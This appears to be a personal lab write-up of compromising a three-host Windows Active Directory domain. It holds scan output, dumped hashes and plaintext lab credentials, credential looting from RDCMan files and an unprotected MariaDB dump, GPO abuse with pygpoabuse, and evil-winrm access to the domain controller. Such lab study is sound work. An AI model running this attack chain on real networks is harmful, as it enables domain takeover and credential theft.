##### Port scan
//3 machines here
97 

```
PORT      STATE SERVICE    VERSION
53/tcp    open  tcpwrapped
88/tcp    open  tcpwrapped
135/tcp   open  tcpwrapped
139/tcp   open  tcpwrapped
445/tcp   open  tcpwrapped
464/tcp   open  tcpwrapped
593/tcp   open  tcpwrapped
3268/tcp  open  tcpwrapped
3269/tcp  open  tcpwrapped
5986/tcp  open  tcpwrapped
| ssl-cert: Subject: commonName=Cloudbase-Init WinRM
| Not valid before: 2026-11-24T08:08:59
|_Not valid after:  2036-11-22T08:08:59
9389/tcp  open  tcpwrapped
49665/tcp open  tcpwrapped
49675/tcp open  tcpwrapped
49808/tcp open  tcpwrapped
```

95
```
PORT      STATE SERVICE         VERSION
135/tcp   open  msrpc           Microsoft Windows RPC
139/tcp   open  netbios-ssn     Microsoft Windows netbios-ssn
445/tcp   open  microsoft-ds?
3389/tcp  open  ms-wbt-server   Microsoft Terminal Services
| rdp-ntlm-info: 
|   Target_Name: SECURA
|   NetBIOS_Domain_Name: SECURA
|   NetBIOS_Computer_Name: SECURE
|   DNS_Domain_Name: secura.yzx
|   DNS_Computer_Name: secure.secura.yzx
|   DNS_Tree_Name: secura.yzx
|   Product_Version: 10.0.19041
|_  System_Time: 2026-11-25T08:24:41+00:00
5001/tcp  open  commplex-link?
| fingerprint-strings: 
|   SIPOptions: 
|     HTTP/1.1 200 OK
|     Content-Type: text/html; charset=ISO-8859-1
|     Content-Length: 132
|_    MAINSERVER_RESPONSE:<serverinfo method="setserverinfo" mainserver="5001" webserver="44444" pxyname="192.168.45.183" startpage=""/>
5985/tcp  open  http            Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
5986/tcp  open  ssl/wsmans?
12000/tcp open  cce4x?
44444/tcp open  cognex-dataman?
| fingerprint-strings: 
|   GetRequest: 
|     HTTP/1.1 200 
|     Set-Cookie: JSESSIONID_APM_44444=255C16A7AC8104CC80D696D37FD78E06; Path=/; HttpOnly
|     Accept-Ranges: bytes
...
|_    HTTP Version Not Supported</title><style type="text/css">h1 {font-family:Tahoma,Arial,sans-serif;color:white;background-color:#525D76;font-size:22px;} h2 {font-family:Tahoma,Arial,sans-serif;color:white;background-color:#525D76;font-size:16px;} h3 {font-family:Tahoma,Arial,sans-serif;color:white;background-color:#525D76;font-size:14px;} body {font-family:Tahoma,Arial,sans-serif;color:black;background-color:white;} b {font-family:Tahoma,Arial,sans-serif;color:white;background-color:#525D76;} p {font-family:Tahoma,Arial,sans-serif;background:white;color:black;font-size:12px;} a {color:black;} a.name {color:black;} .line {height:1px;background-color:#
49664/tcp open  msrpc           Microsoft Windows RPC
49666/tcp open  msrpc           Microsoft Windows RPC
49667/tcp open  msrpc           Microsoft Windows RPC
49669/tcp open  msrpc           Microsoft Windows RPC
49670/tcp open  msrpc           Microsoft Windows RPC
49671/tcp open  msrpc           Microsoft Windows RPC
53637/tcp open  unknown
| fingerprint-strings: 
|   SMBProgNeg, X11Probe, ms-sql-s: 
|_    CLOSE_SESSION
53638/tcp open  unknown
| fingerprint-strings: 
|   SMBProgNeg, X11Probe, ms-sql-s: 
|_    CLOSE_SESSION
```

##### foothold to first host 97
//since we have account, and it is admin in local. The http applicaiton is vuln to a CVE, which leads to admin of 97 as well

Enumerate info:
```
mimikatz

admin a51493b0b06e5e35f855245e71af1d14

└─$ netexec smb 192.168.131.97 -u 'Eric.Wallows' -p 'EricLikesRunning800' --shares
SMB         192.168.131.97  445    DC01             [*] Windows Server 2016 Standard 14393 x64 (name:DC01) (domain:secura.yzx) (signing:True) (SMBv1:True) (Null Auth:True)
SMB         192.168.131.97  445    DC01             [+] secura.yzx\Eric.Wallows:EricLikesRunning800 
SMB         192.168.131.97  445    DC01             [*] Enumerated shares

bloodhound-python -u Eric.Wallows -p 'EricLikesRunning800' -d secura.yzx -ns  192.168.131.97 -c All --zip
```

scan port for 96: got 3306 is open
```
$ip = "192.168.131.96"
1..1024 | ForEach-Object {
    $tcp = New-Object System.Net.Sockets.TcpClient
    if ($tcp.BeginConnect($ip, $_, $null, $null).AsyncWaitHandle.WaitOne(100, $false)) {
        Write-Host "[+] Port $_ is OPEN" -ForegroundColor Green
    }
    $tcp.Close()
}
```
run winPeas: get a credential
```
C:\Users\Administrator\AppData\Local\Microsoft\Remote Desktop Connection Manager

<?xml version="1.0" encoding="utf-8"?>
<Settings programVersion="2.7">
  <AutoSaveFiles>False</AutoSaveFiles>
  <AutoSaveInterval>0</AutoSaveInterval>
  <BuiltInGroups>
    <groups>
      <connected>
        <properties>
          <expanded>False</expanded>
          <name />
        </properties>
        <server>Connect To\era.secura.yzx</server>
      </connected>
      <favorites>
        <properties>
          <expanded>False</expanded>
          <name />
        </properties>
        <server>Connect To\era.secura.yzx</server>
      </favorites>
      <recentlyUsed>
        <properties>
          <maxNumberOfServers>10</maxNumberOfServers>
          <expanded>False</expanded>
          <name />
        </properties>
        <server>Connect To\era.secura.yzx</server>
      </recentlyUsed>
    </groups>
  </BuiltInGroups>
  <ConnectionBarState>Pinned</ConnectionBarState>
  <CredentialsProfiles>
    <credentialsProfiles>
      <credentialsProfile inherit="None">
        <profileName scope="Local">SECURE\apache</profileName>
        <userName>apache</userName>
        <password>New2Era4.!</password>
        <domain>SECURE</domain>
      </credentialsProfile>
    </credentialsProfiles>
```

##### lateral move to 96
```
*Evil-WinRM* PS C:\xampp\mysql\bin> .\mysqldump.exe --version
mysqldump.exe  Ver 10.19 Distrib 10.4.19-MariaDB, for Win64 (AMD64)
*Evil-WinRM* PS C:\xampp\mysql\bin> .\mysqldump.exe --version -u root --all-databases > db.sql
```

Why mysqldump -u root works without a password here
```
Because this is a XAMPP installation (C:\xampp\mysql\bin), XAMPP leaves the MySQL root account password completely blank by default for local development convenience.
When you run mysqldump -u root --all-databases, it succeeds simply because the database itself does not require a password for root—not because a password is being pulled from my.ini.
```
```
--
-- Dumping data for table `creds`
--

LOCK TABLES `creds` WRITE;
/*!40000 ALTER TABLE `creds` DISABLE KEYS */;
INSERT INTO `creds` VALUES ('administrator','Almost4There8.?'),('charlotte','Game2On4.!');
/*!40000 ALTER TABLE `creds` ENABLE KEYS */;
UNLOCK TABLES;
```
From bloodhound:

The user CHARLOTTE@SECURA.YZX has generic write access to the GPO DEFAULT DOMAIN POLICY@SECURA.YZX.

`└─$ python3 pygpoabuse.py secura.yzx/charlotte:'Game2On4.!' -gpo-id "31B2F340-016D-11D2-945F-00C04FB984F9"`
```
[+] ScheduledTask TASK_fa1118a5 created!
```

`PS C:\Windows\system32> net user /domain`
```
The request will be processed at a domain controller for domain secura.yzx.


User accounts for \\dc01.secura.yzx

-------------------------------------------------------------------------------
Admin                    Administrator            charlotte
DefaultAccount           eric.wallows             Guest
john                     krbtgt                   michael
The command completed successfully.

PS C:\Windows\system32> net user john /domain
The request will be processed at a domain controller for domain secura.yzx.

User name                    john
Full Name
Comment
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            11/25/2026 12:18:19 PM
Password expires             1/6/2027 12:18:19 PM
Password changeable          11/26/2026 12:18:19 PM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   Never

Logon hours allowed          All

Local Group Memberships      *Administrators
Global Group memberships     *Domain Users
The command completed successfully.
```
##### login to DC 

`─$ evil-winrm -i 192.168.131.97     -u john  -p 'H4x00r123..'`

```                                     
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\john\Documents> whoami /groups

GROUP INFORMATION
-----------------

Group Name                                 Type             SID          Attributes
========================================== ================ ============ ===============================================================
Everyone                                   Well-known group S-1-1-0      Mandatory group, Enabled by default, Enabled group
BUILTIN\Administrators                     Alias            S-1-5-32-544 Mandatory group, Enabled by default, Enabled group, Group owner
```

##### lesson learned
- mysqldump, if in xammp, we can run it without root passwd.
- writeown to GPO
